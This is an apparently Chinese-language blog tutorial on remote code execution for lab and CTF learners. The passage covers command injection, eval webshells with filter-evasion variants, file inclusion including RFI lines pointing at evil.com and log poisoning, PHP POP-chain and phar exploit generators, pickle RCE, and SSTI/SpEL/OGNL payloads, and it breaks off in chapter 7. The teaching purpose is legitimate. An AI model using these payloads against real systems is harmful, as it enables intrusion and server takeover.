---
title: RCE 远程代码执行漏洞 · 保姆级完全笔记
date: 2026-12-15 22:20:00
tags:
  - RCE
  - 网络安全
  - 笔记
  - Web安全
categories:
  - 网安
excerpt: "从原理到实战的 RCE 笔记：命令执行、代码执行、文件包含、反序列化、SSTI、组件漏洞与绕过技巧。"
---

> 本文为个人学习笔记，仅用于授权环境下的学习与自测，请勿用于未授权测试。

**这份笔记写给谁**：已经会 HTTP、会一点 PHP、做过文件上传，但一看到 RCE 就发懵的人。全文不假设你有任何安全基础，每个概念都从「它为什么存在」讲起。

**怎么用**：第 1～2 章先建立地图和前置知识（约 1 小时），第 3～6 章是主干（约 1 周），第 9 章开始是「会做」和「做得好」的分水岭。每章末尾的「踩坑清单」建议先看一遍再动手。

**关于配图**：文中所有终端截图是按真实操作流程还原的示意图（命令、回显格式、报文结构都与真实环境一致），用于理解流程；你本机的路径、IP、用户可能不同，以实际为准。

---

## 学习地图
```plain
前置：HTTP 参数 → Linux 命令 → PHP 危险函数
  │
  ├─ 3. 命令执行 ──┐
  ├─ 4. 代码执行 ──┤
  ├─ 5. 文件包含 ──┼──→ 都能直达 RCE
  ├─ 6. 反序列化 ──┤   （重点，也是难点）
  ├─ 7. SSTI/表达式┤
  └─ 8. 组件漏洞 ──┘
         │
         ▼
  9. 绕过与盲打（有过滤怎么办、没回显怎么办）
         │
         ▼
 10. 后利用（反弹 Shell → 提权 → 维持 → 横向）
         │
         ▼
 11. 代码审计（从「会用」到「会挖」）
```

---

## 第 0 章 · 十分钟搭好实验环境
**不要在没有环境的情况下看笔记**，RCE 是手上功夫，光看没用。

### 0.1 三条路，选最省事的一条
| 方式 | 命令 / 做法 | 适合 |
| --- | --- | --- |
| DVWA（新手第一站） | `docker run -d -p 8080:80 vulnerables/web-dvwa` | 命令注入、文件包含 |
| Vulhub（组件漏洞必备） | 进对应目录后 `docker compose up -d` | Struts2、Shiro、Log4j2 |
| 本地 PHP（写 demo 最快） | 装 phpstudy，起一个站点 | 反序列化、eval 实验 |


### 0.2 本地起一个 PHP 测试站
新建 `www/` 目录，放一个 `test.php`，用命令行起服务：

```bash
php -S 0.0.0.0:8000 -t ./www
```

浏览器打开 `http://127.0.0.1:8000/test.php` 就能跑。后面所有 demo 都可以这样验证。

**必须养成的一个习惯**：任何一个 payload，先在本地确认「它真的会执行」，再去打靶场。否则你永远分不清是 payload 错了，还是环境不对。

---

## 第 1 章 · 先搞懂 RCE 是什么
### 1.1 一句话定义
**RCE = Remote Code Execution，远程代码执行。** 攻击者通过一个远端的输入点，让服务器执行了「攻击者想要执行的代码或命令」。

拆开看三个词：

+ **Remote（远程）**：隔着网络，不用碰服务器
+ **Code（代码）**：不是改数据、不是读文件，是**执行**
+ **Execution（执行）**：服务器上的 CPU 真的跑起来了

### 1.2 命令执行 vs 代码执行：最容易混的一对
新手最大的困惑在这里。它们的差别是「拼到哪一层」：

| | 命令执行 | 代码执行 |
| --- | --- | --- |
| 拼进什么 | 拼进 **Shell 命令字符串** | 拼进 **语言解释器** |
| 谁在解析 | `bash`<br/> / `sh`<br/> / `cmd.exe` | PHP / Java / Python |
| 典型函数 | `system()`<br/>`exec()`<br/>`shell_exec()` | `eval()`<br/>`assert()` |
| 典型 payload | `127.0.0.1; whoami` | `phpinfo();` |
| 危害 | 能以 Web 用户身份跑系统命令 | 能写文件、能调系统命令，等价于 RCE |


<!-- 这是一张图片，ocr 内容为： -->
![](https://Feng9527-alt.github.io/Feng.github.io/images/rce/rce-01.png)

<!-- 这是一张图片，ocr 内容为： -->
![](https://Feng9527-alt.github.io/Feng.github.io/images/rce/rce-02.png)

**一句话区分**：命令执行是「我的话被当成**命令**」，代码执行是「我的话被当成**代码**」。代码执行一般更强，因为它能自己再调 `system()`。

### 1.3 为什么 RCE 是最高危
所有漏洞都可以按「能干什么」排个序：

```plain
信息泄露 < 越权 < SQL 注入 < 文件读写 < RCE
```

RCE 之上就没了。拿到 RCE 意味着：

1. 服务器上**任何文件**都能读（包括数据库密码、源码、flag）
2. **任何命令**都能跑（能装后门、能横向到内网）
3. 通常能顺着提权拿到 **root / SYSTEM**

所以在 CTF 里，RCE 类题目往往分值最高；在真实攻防里，RCE 是「打进内网」的入场券。

### 1.4 RCE 的全景图
<!-- 这是一张图片，ocr 内容为： -->
![](https://Feng9527-alt.github.io/Feng.github.io/images/rce/rce-03.png)

记住这张图。后面每一章，都是在讲其中一条分支。**做题时先判断「这道题走哪条分支」**，比上来就乱试有效得多。

---

## 第 2 章 · 零基础必须的前置知识
### 2.1 一次 HTTP 请求到底发生了什么
```plain
浏览器/curl  ──HTTP 请求──→  Web 服务器（Nginx/Apache）──→  PHP-FPM/Java  ──→  你的代码
     ↑                                                                          │
     └──────────────────  HTTP 响应（HTML/JSON）  ←───────────────────────────┘
```

关键在于中间那一步：**你发过去的每一个参数，最后都会变成代码里的一个变量。**

```http
GET /ping.php?ip=127.0.0.1 HTTP/1.1
Host: 10.0.0.9
```

到了服务器上就变成：

```php
$ip = $_GET['ip'];   // $ip 的值是 "127.0.0.1"，完全由你控制
```

**「完全由你控制」这五个字，就是所有注入类漏洞的源头。**

### 2.2 参数进去之后，通常被怎么处理
三种情况，对应三种命运：

| 处理方式 | 后果 |
| --- | --- |
| 直接拼进命令/代码 | **RCE**（本笔记的主题） |
| 拼进 SQL | SQL 注入 |
| 当作文件名/路径用 | 文件包含、任意文件读取 |


### 2.3 Linux 命令行：只学这 5 个概念就够开始
| 概念 | 符号 | 例子 | 作用 |
| --- | --- | --- | --- |
| 管道 | `\|` | `cat /etc/passwd \| grep root` | 前一个的输出给后一个当输入 |
| 重定向 | `>`<br/>`>>` | `echo hi > /tmp/a.txt` | 把输出写进文件 |
| 命令分隔 | `;`<br/>`&`<br/>`&&`<br/>`\|\|` | `id; whoami` | 一次执行多条 |
| 命令替换 | ```<br/>`$()` | `echo $(whoami)` | 先执行里面的，把结果当参数 |
| 后台运行 | `&` | `sleep 100 &` | 不阻塞当前终端 |


这四个符号，就是命令注入的「弹药」。详见第 3.4 节。

### 2.4 PHP 里「会执行东西」的四类写法
先有个整体印象，后面逐章展开：

```php
// 第一类：直接执行系统命令
system("ping -c 1 " . $_GET['ip']);

// 第二类：把字符串当 PHP 代码执行
eval($_GET['code']);

// 第三类：把文件内容当 PHP 代码执行（文件包含）
include($_GET['file']);

// 第四类：把字符串还原成对象，对象里的魔术方法会执行
$obj = unserialize($_GET['data']);
```

**记法**：**命令、代码、文件、对象**——四类「可以被解析的东西」，四个入口。

---

## 第 3 章 · 命令执行漏洞
### 3.1 原理
后端需要调系统命令（ping、ffmpeg、imagemagick、git…），于是把用户输入拼进命令字符串：

```php
$ip   = $_GET['ip'];
$cmd  = "ping -c 1 " . $ip;   // 拼接
system($cmd);                  // 交给 shell
```

你传 `127.0.0.1`，shell 收到 `ping -c 1 127.0.0.1`，一切正常。 你传 `127.0.0.1; whoami`，shell 收到 `ping -c 1 127.0.0.1; whoami`，于是**先 ping，再执行 whoami**。

### 3.2 危险函数清单
| 语言 | 函数 | 说明 |
| --- | --- | --- |
| PHP | `system()` | 执行并**直接输出**结果 |
| PHP | `exec()` | 执行，返回最后一行，需自己打印 |
| PHP | `shell_exec()` | 执行，返回**全部输出**（常配合 `echo`<br/>） |
| PHP | `passthru()` | 执行并输出**二进制**原始数据 |
| PHP | `popen()`<br/> / `proc_open()` | 打开进程，可交互 |
| PHP | 反引号 ``cmd`` | 等价于 `shell_exec()` |
| Java | `Runtime.getRuntime().exec()` | 最经典，注意它**不走 shell**，`;`<br/> 无效 |
| Java | `ProcessBuilder` | 同上，参数要分开传 |
| Python | `os.system()`<br/> / `os.popen()`<br/> / `subprocess.*` | 注意 `shell=True`<br/> 才走 shell |
| Node.js | `child_process.exec()`<br/> / `execSync()` | `exec`<br/> 走 shell，`execFile`<br/> 不走 |


**Java 的坑**：`Runtime.exec("ping -c 1 " + ip)` 里的 `; whoami`**不会**被当成新命令，因为没有 shell 参与。这时要想办法让程序自己调 shell，比如 `exec(new String[]{"/bin/sh","-c",cmd})`。

### 3.3 最小可运行 demo
```php
<?php
// demo.php —— 只在自己机器上跑
$ip = $_GET['ip'] ?? '';
echo "<pre>";
system("ping -c 1 " . $ip);
echo "</pre>";
```

访问：

```bash
curl 'http://127.0.0.1:8000/demo.php?ip=127.0.0.1'
curl 'http://127.0.0.1:8000/demo.php?ip=127.0.0.1;id'
```

第二条如果回显了 `uid=...`，你就成功复现了人生第一个 RCE。

### 3.4 连接符：命令注入的弹药库
<!-- 这是一张图片，ocr 内容为： -->
![](https://Feng9527-alt.github.io/Feng.github.io/images/rce/rce-04.png)

| 符号 | 含义 | 执行条件 | 备注 |
| --- | --- | --- | --- |
| `;` | 顺序执行 | 一定执行 | Linux 最常用 |
| `\|` | 管道，前面输出当后面输入 | 一定执行 | 回显可能被吞，看情况 |
| `\|\|` | 前面**失败**才执行后面 | 前面成功则不执行 | 适合「前一条会报错」的场景 |
| `&` | 放后台，继续执行后面 | 一定执行 | |
| `&&` | 前面**成功**才执行后面 | 前面成功才执行 | |
| `%0a` | 换行符 | 一定执行 | URL 里要编码 |
| ```<br/>`$()` | 命令替换 | 一定执行 | 结果会作为参数，回显位置不同 |


**实战选择顺序**：`;` → `|` → `||` → `%0a` → `$()`。被过滤了就换下一个。

### 3.5 手把手：DVWA 的 Command Injection
<!-- 这是一张图片，ocr 内容为： -->
![](https://Feng9527-alt.github.io/Feng.github.io/images/rce/rce-05.png)

步骤：

1. 打开 DVWA → 左侧 `Command Injection` → 难度选 `Low`
2. 输入框填 `127.0.0.1`，点 Submit，看到 ping 结果
3. 改填 `127.0.0.1; whoami`，看到 `www-data`
4. 改填 `127.0.0.1; cat /etc/passwd`，看到系统用户
5. 改填 `127.0.0.1; id`，确认权限

**为什么要先 whoami**：确认命令真的执行了，同时知道当前是哪个用户，这决定了你接下来能读哪些文件。

### 3.6 回显去哪了？三种情况
新手经常以为「没回显 = 没执行」，这是最大的误解。

| 情况 | 现象 | 对策 |
| --- | --- | --- |
| 有回显 | 结果直接显示在页面 | 正常利用 |
| 无回显但有延时 | 页面卡住几秒 | `sleep 5`<br/> / `ping -c 5 127.0.0.1`<br/> 做时间盲注 |
| 无回显无延时 | 什么都看不到 | DNSLog 外带、或把结果写进网站目录再访问 |


无回显的详细打法见第 9.3 节。

### 3.7 常见错误认知
+ ❌「过滤了 `;` 就安全了」→ 还有 `|`、`&&`、`%0a`、`$()`
+ ❌「过滤了空格就安全了」→ 还有 `${IFS}`、`<`、`%09`
+ ❌「用了 `escapeshellarg()` 就万无一失」→ 要看它包的是整个参数还是只包了变量（`escapeshellarg` 加了单引号，但如果你把它放在双引号里就前功尽弃）
+ ❌「这是内网功能，没人能访问」→ SSRF 可以把请求打进来

---

## 第 4 章 · 代码执行漏洞
### 4.1 eval：把字符串当代码跑
<!-- 这是一张图片，ocr 内容为： -->
![](https://Feng9527-alt.github.io/Feng.github.io/images/rce/rce-06.png)

```php
<?php
eval($_GET['code']);
```

访问 `?code=phpinfo();`，页面会直接输出 phpinfo —— 因为 `eval` 的作用就是**把字符串当成 PHP 代码编译执行**。

它是语言提供的功能，本身不是漏洞；**一旦参数可控，就是漏洞。**

### 4.2 eval 的同族们
| 函数 | 说明 | 版本注意 |
| --- | --- | --- |
| `eval()` | 执行任意 PHP 代码 | 一直是语言结构 |
| `assert()` | 旧版可传字符串当代码执行 | PHP 7.2 起弃用字符串，**PHP 8 移除**该行为 |
| `preg_replace()` | `/e`<br/> 修饰符会把替换结果当代码执行 | **PHP 7.0 已移除**`/e` |
| `create_function()` | 内部就是 eval | **PHP 8 移除** |
| `call_user_func()` | 回调任意函数 | 配合「用户可控函数名」才危险 |
| `array_map()`<br/> / `usort()` | 回调类 | 同上 |
| 可变函数 `$f()` | `$f = 'system'; $f('id');` | 函数名可控即 RCE |


**版本差异是新手最大的坑**：网上很多教程是 PHP 5 时代的，`preg_replace /e` 和字符串 `assert` 在你本机 PHP 7/8 上根本跑不通。跑不通先查版本，别怀疑自己。

### 4.3 一句话木马是怎么工作的
```php
<?php @eval($_POST['cmd']); ?>
```

拆开看：

+ `$_POST['cmd']`：从 POST 请求里取 `cmd` 参数
+ `@`：压制报错，让页面不输出错误信息
+ `eval(...)`：把取到的内容当 PHP 代码执行

所以「一句话木马」本质就是**一个把 POST 参数当代码执行的 eval**。你 POST `cmd=phpinfo();` 它就执行 phpinfo，POST `cmd=system('id');` 它就执行 id。

同族的变形：

```php
<?php @assert($_POST['cmd']); ?>          // PHP 5 时代
<?php @system($_POST['cmd']); ?>          // 直接当命令
<?php $a='sys'.'tem'; $a($_POST['x']); ?> // 拆字母绕 WAF
```

### 4.4 怎么发现代码执行点
看源码里有没有这几种形态：

```php
eval($input);                          // 直接可疑
call_user_func($func, $arg);           // $func 可控就危险
$func = $_GET['f']; $func();           // 可变函数
preg_replace('/.*/e', $input, '');     // PHP5 时代
include($file);                        // 第 5 章
unserialize($data);                    // 第 6 章
```

---

## 第 5 章 · 文件包含 → RCE
### 5.1 include 在干什么
`include` / `require` 的作用是：**把指定文件的 PHP 代码读进来执行**。注意不是「显示」，是「执行」。

```php
// index.php
include($_GET['page'] . '.php');
```

正常访问 `?page=about`，会加载 `about.php`。 但参数完全可控，你就可以让它加载**任意文件**。

<!-- 这是一张图片，ocr 内容为： -->
![](https://Feng9527-alt.github.io/Feng.github.io/images/rce/rce-07.png)

### 5.2 LFI：本地文件包含
```plain
?page=../../../../etc/passwd
?page=../../../../flag
```

如果被拼了 `.php` 后缀，常见的绕过：

```plain
?page=../../../../etc/passwd%00      # PHP < 5.3.4 空字节截断
?page=php://filter/convert.base64-encode/resource=../../../../flag
?page=../../../../flag.php/          # 部分场景可用
```

空字节截断在老版本才有，PHP 5.3.4 之后已修复。现在主要用**伪协议**绕过后缀。

### 5.3 RFI：远程文件包含
```plain
?page=http://evil.com/shell.txt
?page=\\evil.com\shell.txt        # Windows
```

前提：`allow_url_include = On`（默认 **Off**）。 一旦能 RFI，直接包含你服务器上的 `shell.txt`（内容是 `<?php system($_GET[1]);?>`）就 getshell 了。

### 5.4 伪协议：读源码、执行代码的万能钥匙
| 协议 | 用法 | 作用 | 前提 |
| --- | --- | --- | --- |
| `php://filter` | `php://filter/convert.base64-encode/resource=index.php` | 以 base64 读出文件内容，**不会执行** | 无 |
| `php://input` | `php://input`<br/>，POST 体写代码 | 把 POST 内容当 PHP 执行 | `allow_url_include=On` |
| `data://` | `data://text/plain,<?php system('id');?>` | 直接构造内容执行 | `allow_url_include=On` |
| `phar://` | `phar://upload/a.jpg` | 触发 phar 里的反序列化 | 见 6.10 |
| `zip://` | `zip://upload/a.zip%23shell` | 包含压缩包内的文件 | `#`<br/> 要编码为 `%23` |
| `file://` | `file:///etc/passwd` | 读本地文件 | 无 |


`**php://filter**`** 是流量里出现频率最高的一个**，记住两个常用链：

```plain
php://filter/convert.base64-encode/resource=index.php        # 读源码
php://filter/read=convert.base64-encode/resource=/flag        # 读 flag
```

### 5.5 日志包含：把「读文件」升级成「执行」
这是 LFI 变 RCE 最经典的套路，原理是**日志文件里会记录你请求的内容**。

以 Nginx 为例，access.log 长这样：

```plain
10.0.0.5 - - [28/Nov/2026:20:11:03 +0800] "GET /<?php eval($_POST[1]);?> HTTP/1.1" 404 153
```

注意：你请求的 URL 被原样写进了日志。于是：

1. 请求一个包含 PHP 代码的 URL（故意让它 404）
2. 用 LFI 去包含 `/var/log/nginx/access.log`
3. 日志里的 `<?php eval($_POST[1]);?>` 被 PHP 执行
4. 此时 POST `1=system('id');`，就拿到了命令执行

<!-- 这是一张图片，ocr 内容为： -->
![](https://Feng9527-alt.github.io/Feng.github.io/images/rce/rce-08.png)

常见日志路径：

```plain
/var/log/nginx/access.log
/var/log/apache2/access.log
/var/log/httpd/access_log
/var/log/auth.log            # SSH 登录日志，可以把 payload 当用户名
/proc/self/fd/1  /proc/self/environ
```

日志包含常被 WAF 拦，因为 URL 里出现 `<?php`。绕过方法：把 payload 放到 `User-Agent` 里，然后包含日志（UA 也会被记录）。

### 5.6 Session 文件包含
PHP 会把 session 内容写到文件里，路径通常是 `/tmp/sess_<PHPSESSID>`。

思路：

1. 找到一处「能把用户输入写进 session」的功能（登录名、个人简介）
2. 提交 `<?php system($_GET[1]);?>`
3. 用 LFI 包含 `/tmp/sess_你的sessionid`

### 5.7 组合拳：上传 + 包含
这是真实场景里最常见的组合：

```plain
上传一张图片马（图片头 + PHP 代码）→ 得到路径 /upload/xxx.jpg
→ 用 include 包含它 → 图片里的 PHP 被当代码执行
```

单纯上传图片马是死的（Web 服务器不解析 `.jpg`），**配合文件包含就活了**。

---

## 第 6 章 · 反序列化漏洞（重点）
这一章是整份笔记的核心，也是面试和 CTF 出现频率最高的部分。**慢一点没关系，务必每一节都动手跑通。**

### 6.1 序列化是什么，为什么需要它
PHP 运行结束，内存里的对象就没了。如果要把一个对象**存到文件、传到另一台机器、放进缓存**，就得把它变成一串字节——这就是**序列化**。

反过来，把这串字节还原成对象，叫**反序列化**。

```plain
对象（内存里）  --serialize()-->  字符串  --存/传--> 字符串  --unserialize()-->  对象
```

生活类比：序列化 = 把乐高模型拆成零件打包寄走；反序列化 = 收到零件按图纸重新拼起来。

问题出在哪？**「重新拼起来」的时候，PHP 会自动调用对象里的某些方法（魔术方法）。** 如果这串字节是攻击者构造的，他就能控制「拼什么对象、属性是什么值」，从而触发危险方法。

### 6.2 序列化串的格式：一个字符都不能错
```php
<?php
class User {
    public  $name    = 'kivvs';
    private $isAdmin = false;
}
echo serialize(new User());
```

输出：

```plain
O:4:"User":2:{s:4:"name";s:5:"kivvs";s:13:"\0User\0isAdmin";b:0;}
```

<!-- 这是一张图片，ocr 内容为： -->
![](https://Feng9527-alt.github.io/Feng.github.io/images/rce/rce-09.png)

逐段读：

| 片段 | 含义 |
| --- | --- |
| `O:4` | Object，类名长度 4 |
| `"User"` | 类名 |
| `:2` | 有 2 个属性 |
| `{ ... }` | 属性列表 |
| `s:4:"name"` | 字符串，长度 4，内容是 name |
| `s:5:"kivvs"` | 字符串，长度 5，值是 kivvs |
| `s:13:"\0User\0isAdmin"` | 私有属性，键名带 `\0类名\0`<br/> 前缀，共 13 字节 |
| `b:0` | 布尔 false |


**记忆口诀**：

```plain
O:长度:"类名":属性个数:{ 属性名 ; 值 ; 属性名 ; 值 ; }
```

常用类型：

| 类型 | 写法 | 例子 |
| --- | --- | --- |
| 字符串 | `s:长度:"内容"` | `s:3:"abc"` |
| 整数 | `i:值` | `i:100` |
| 浮点 | `d:值` | `d:1.5` |
| 布尔 | `b:0`<br/> / `b:1` | `b:1` |
| 空 | `N;` | `N;` |
| 数组 | `a:个数:{键;值;...}` | `a:1:{i:0;s:1:"a";}` |
| 对象 | `O:长度:"类名":个数:{...}` | 见上 |


**最常见的错误**：长度算错。`"kivvs"` 是 5，你写 `s:4` 就整串还原失败。私有属性记得把 `\0` 算进去（每个 `\0` 算 1 字节）。

### 6.3 三种属性可见性，在序列化里长得很不一样
```php
class A {
    public    $pub  = 1;   // s:3:"pub"
    protected $pro  = 2;   // s:6:"\0*\0pro"
    private   $pri  = 3;   // s:6:"\0A\0pri"
}
```

| 可见性 | 序列化后的键名 | 长度计算 |
| --- | --- | --- |
| public | `属性名` | 就是名字长度 |
| protected | `\0*\0属性名` | 3 + 名字长度 |
| private | `\0类名\0属性名` | 1 + 类名长度 + 1 + 名字长度 |


**为什么重要**：手工构造 payload 时，如果你不知道原属性是 private，写成了 `s:3:"pri"`，PHP 会认为这是个**不存在的动态属性**，反序列化后对象里就没有那个值，链子就断了。**这是 90% 的新手在这里卡住的原因。**

### 6.4 魔术方法：不用你调用，PHP 自己会调
<!-- 这是一张图片，ocr 内容为： -->
![](https://Feng9527-alt.github.io/Feng.github.io/images/rce/rce-10.png)

| 魔术方法 | 什么时候自动执行 | 在反序列化中的地位 |
| --- | --- | --- |
| `__construct()` | `new`<br/> 时 | **利用不到**（unserialize 不会调用它） |
| `__destruct()` | 对象销毁 / 脚本结束 | ★★★ 最常用入口 |
| `__wakeup()` | `unserialize()`<br/> 之后立刻 | ★★★ 还原完就跑 |
| `__sleep()` | `serialize()`<br/> 之前 | 少数题用来控制字段 |
| `__toString()` | 对象被当字符串用（`echo`<br/>、`.`<br/> 拼接） | ★★★ 链上中转站 |
| `__call()` | 调用了不存在的方法 | ★★ 跳板 |
| `__callStatic()` | 调用不存在的静态方法 | ★ |
| `__get()`<br/> / `__set()` | 读写不存在或不可见属性 | ★★ 配合属性覆盖 |
| `__invoke()` | 把对象当函数 `$obj()` | ★★ |
| `__isset()`<br/> / `__unset()` | 对不可见属性用 `isset`<br/>/`unset` | ★ |
| `__clone()` | `clone`<br/> 时 | 少见 |


**记住一句话**：反序列化漏洞 = **攻击者控制属性值 + 魔术方法里恰好有危险操作**。

### 6.5 第一个完整的反序列化 demo
```php
<?php
// demo.php
class User {
    public $name;
    private $isAdmin = false;

    public function __destruct() {
        if ($this->isAdmin) {
            echo "你是管理员，flag{you_got_admin}\n";
        } else {
            echo "你是普通用户 {$this->name}\n";
        }
    }
}

$data = $_GET['data'] ?? '';
if ($data) {
    unserialize($data);   // 危险点
}
```

正常访问：`?data=` 空，什么也不输出。 构造 payload：

```plain
O:4:"User":2:{s:4:"name";s:5:"kivvs";s:13:"\0User\0isAdmin";b:1;}
```

访问 `?data=O:4:"User":2:{s:4:"name";s:5:"kivvs";s:13:"%00User%00isAdmin";b:1;}`

URL 里 `\0` 要写成 `%00`。如果工具不让传，用 POST + Burp 抓包改。

<!-- 这是一张图片，ocr 内容为： -->
![](https://Feng9527-alt.github.io/Feng.github.io/images/rce/rce-11.png)

你就完成了一次「属性覆盖」型反序列化利用。**注意它甚至不需要 POP 链**——魔术方法里直接就有危险逻辑。

### 6.6 POP 链：当危险点不在一处时
真实题目里，`__destruct` 里通常没有 `system()`。危险点散落在各个类里，需要**用属性把对象串起来**，让 PHP 自己一步步调用过去。

思想来源：面向对象编程里叫 Property-Oriented Programming（属性导向编程），攻击者把「属性」当「代码」用。

<!-- 这是一张图片，ocr 内容为： -->
![](https://Feng9527-alt.github.io/Feng.github.io/images/rce/rce-12.png)

**造一条链的标准流程**：

1. **找入口**：哪个魔术方法会被自动调用（`__destruct` / `__wakeup`）
2. **看它做了什么**：里面有没有 `echo $this->x`（触发 `__toString`）、`$this->x->method()`（触发 `__call`）、`include $this->x`（文件包含）、`eval($this->x)`（直接 RCE）
3. **搭到下一个类**：把 `$this->x` 设成另一个类的对象
4. **重复直到落地**：最后一步必须能执行代码/命令
5. **写 exp 生成 payload**：用 PHP 脚本 `new` 出对象再 `serialize()`，别手写

**一个最小的三段链**：

```php
<?php
class A {
    public $obj;
    public function __destruct() {
        echo $this->obj;              // ① 对象被当字符串 → 触发 __toString
    }
}
class B {
    public $c;
    public function __toString() {
        $this->c->run();              // ② 调用不存在的方法 → 触发 __call
        return '';
    }
}
class C {
    public $code;
    public function __call($name, $args) {
        eval($this->code);            // ③ 落地
    }
}
```

链条：`A::__destruct` → 「B 被 echo」→ `B::__toString` → 「C 没有 run 方法」→ `C::__call` → `eval`

exp：

```php
<?php
class A { public $obj; }
class B { public $c; }
class C { public $code; }

$a = new A();
$b = new B();
$c = new C();
$c->code = 'system("cat /flag");';   // 落地命令
$b->c    = $c;
$a->obj  = $b;
echo serialize($a);
```

输出（这就是要提交的 payload）：

```plain
O:1:"A":1:{s:3:"obj";O:1:"B":1:{s:1:"c";O:1:"C":1:{s:4:"code";s:20:"system("cat /flag");";}}}
```

注意 `s:20` 是 `system("cat /flag");` 的长度。**永远用 exp 生成，不要手写长度。**

### 6.7 在真实题目里怎么找链
题目给的源码通常几百行，不可能逐行读完。按这个顺序看：

1. **搜 **`**unserialize(**` → 找到入口，确认参数名
2. **搜所有 **`**function __**` → 列出所有魔术方法，这就是「候选节点」
3. **对每个魔术方法，看它用到的属性**：`$this->xxx` 被拿去干嘛了 - 进 `echo` / 字符串拼接 → 下一个节点要是 `__toString` - 进 `->某个不存在的方法` → 下一个节点要有 `__call` - 进 `include` / `file_get_contents` → 可以读文件 - 进 `eval` / `system` / `call_user_func` → **终点**
4. **画图**：把「A 的哪个属性 → 指向 B」画出来，避免绕晕
5. **用 exp 验证**：本地起环境，跑一遍，看会不会报错

### 6.8 `__wakeup` 绕过（CVE-2016-7124）
有些题在 `__wakeup()` 里做了检查，比如：

```php
public function __wakeup() {
    $this->isAdmin = false;   // 把权限重置了
}
```

利用方法：**让序列化串里声明的属性个数大于真实个数**。

```plain
原串： O:4:"User":2:{s:4:"name";...;s:13:"\0User\0isAdmin";b:1;}
改后： O:4:"User":3:{s:4:"name";...;s:13:"\0User\0isAdmin";b:1;}
                  ↑ 把 2 改成 3
```

PHP 在属性数量对不上时会**跳过 **`**__wakeup**`，但对象还是被还原了，于是你的 `isAdmin=true` 生效。

**影响版本**：PHP < 5.6.25、PHP 7 < 7.0.10。

### 6.9 phar 反序列化
`phar://` 是 PHP 的「PHP 归档」协议。**只要对一个 phar 文件做文件操作，PHP 就会自动反序列化它的元数据**，哪怕你没写 `unserialize()`。

触发点很多：

```php
file_exists($file);
file_get_contents($file);
getimagesize($file);
is_dir($file);
```

利用条件：

1. 能上传一个文件（内容以 `<?php __HALT_COMPILER();` 结尾即可，改后缀成 `.jpg` 也能过）
2. 有一处文件操作函数的参数可控

生成 phar（需要 `phar.readonly=0`）：

```php
<?php
class Evil {
    public $cmd;
    public function __destruct() { system($this->cmd); }
}
@unlink('evil.phar');
$p = new Phar('evil.phar');
$p->startBuffering();
$p->setStub("<?php __HALT_COMPILER(); ?>");
$p->setMetadata(new Evil());
$p->addFromString('test.txt', 'test');
$p->stopBuffering();
```

然后把 `evil.phar` 改名为 `evil.jpg` 上传，URL 传 `phar://upload/evil.jpg` 触发。

**注意**：生成 phar 需要 `phar.readonly=0`（默认是 1，会报 `phar creation is disabled`），用 `php -d phar.readonly=0 exp.php` 跑即可。而**读取** phar 时总会触发元数据反序列化，不需要改配置。

### 6.10 Java 反序列化（另一条大山）
Java 的反序列化只认一个东西：`ObjectInputStream.readObject()`。

入口特征：

```java
ObjectInputStream ois = new ObjectInputStream(request.getInputStream());
Object obj = ois.readObject();     // 危险点
```

Java 没有 PHP 那些魔术方法，但它有 **gadget chain**：一堆库里的类，它们的 `readObject()` 会做危险操作，组合起来就能 RCE。

常用工具：

| 工具 | 用途 |
| --- | --- |
| `ysoserial` | 生成 Java 反序列化 payload，内置几十条链 |
| `ysoserial.net` | .NET 版 |
| `marshalsec` | 起 LDAP/RMI 服务，配合 JNDI 打 |
| `JNDI-Injection-Exploit` | 一键起 JNDI 服务 |


典型链：`CommonsCollections`、`CommonsBeanutils`、`Jdk7u21`、`Spring`、`Groovy`。

触发点不一定是 `readObject`，凡是能「反序列化外部数据」的地方都算：

+ Shiro 的 `rememberMe`（AES 硬编码 key）
+ Fastjson 的 `JSON.parseObject`（autoType）
+ Log4j2 的 JNDI lookup
+ WebLogic / JBoss 的 T3、IIOP 协议
+ XStream、Hessian、Dubbo

**零基础建议**：先把 PHP 反序列化彻底吃透（同样的思想），Java 方向等你学完 Java 语法和反射再回来。这两块的问题结构是一样的：**可控数据 → 反序列化 → gadget → 危险方法**。

### 6.11 其他语言
| 语言 | 危险点 | 特点 |
| --- | --- | --- |
| Python | `pickle.loads()` | `__reduce__`<br/> 可回任意函数 |
| Python | `yaml.load()` | 用 `!!python/object/apply` |
| Node.js | `unserialize`<br/> 模块 | 可原型链污染 |
| Ruby | `Marshal.load()` | `_load`<br/> 方法 |


Python 例子：

```python
import pickle, os
class Evil:
    def __reduce__(self):
        return (os.system, ('id',))
pickle.dumps(Evil())
```

### 6.12 反序列化防御
```php
// ❌ 错：什么都收
$obj = unserialize($_POST['data']);

// ✅ 对：禁止实例化类，只允许数组
$obj = unserialize($_POST['data'], ['allowed_classes' => false]);

// ✅ 更好：用 JSON
$obj = json_decode($_POST['data'], true);
```

Java 侧：`ObjectInputFilter` 白名单、禁用危险 gadget 库、及时升级。

---

## 第 7 章 · 模板注入 SSTI 与表达式注入
### 7.1 SSTI 是什么
模板引擎（Twig、Jinja2、FreeMarker）允许在模板里写表达式：

```plain
<p>Hello {{ name }}</p>
```

如果 `name` 来自用户，而用户传了 `{{ 7*7 }}`，页面显示 `49` —— 说明**你的输入被当成模板代码执行了**。

<!-- 这是一张图片，ocr 内容为： -->
![](https://Feng9527-alt.github.io/Feng.github.io/images/rce/rce-13.png)

### 7.2 判断顺序
```plain
1. 传 {{7*7}}       → 回显 49        → 存在模板注入
2. 传 {{7*'7'}}     → 回显 7777777   → 是 Jinja2（Twig 会报错或不同结果）
3. 传 ${7*7}        → 回显 49        → 是 FreeMarker / 其他
4. 传 <%= 7*7 %>    → 回显 49        → 是 EJS / ERB
```

**不同引擎的 payload 完全不同，所以第 2 步「指纹识别」很重要。**

### 7.3 Jinja2 的经典利用链
```plain
{{ config }}                          # 泄露配置、SECRET_KEY
{{ ''.__class__.__mro__ }}            # 看继承链
{{ ''.__class__.__mro__[1].__subclasses__() }}   # 列出所有类
# 在结果里找到 subprocess.Popen 或 os._wrap_close，索引记为 N
{{ ''.__class__.__mro__[1].__subclasses__()[N].__init__.__globals__['os'].popen('id').read() }}
```

FreeMarker：

```plain
<#assign ex="freemarker.template.utility.Execute"?new()> ${ ex("id") }
```

### 7.4 表达式注入：SpEL 与 OGNL
| 场景 | 语言 | payload 特征 |
| --- | --- | --- |
| Spring `@Value`<br/>、`SpelExpressionParser` | SpEL | `${T(java.lang.Runtime).getRuntime().exec('id')}` |
| Struts2 参数处理 | OGNL | `%{(#_='multipart/form-data').(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)...}` |


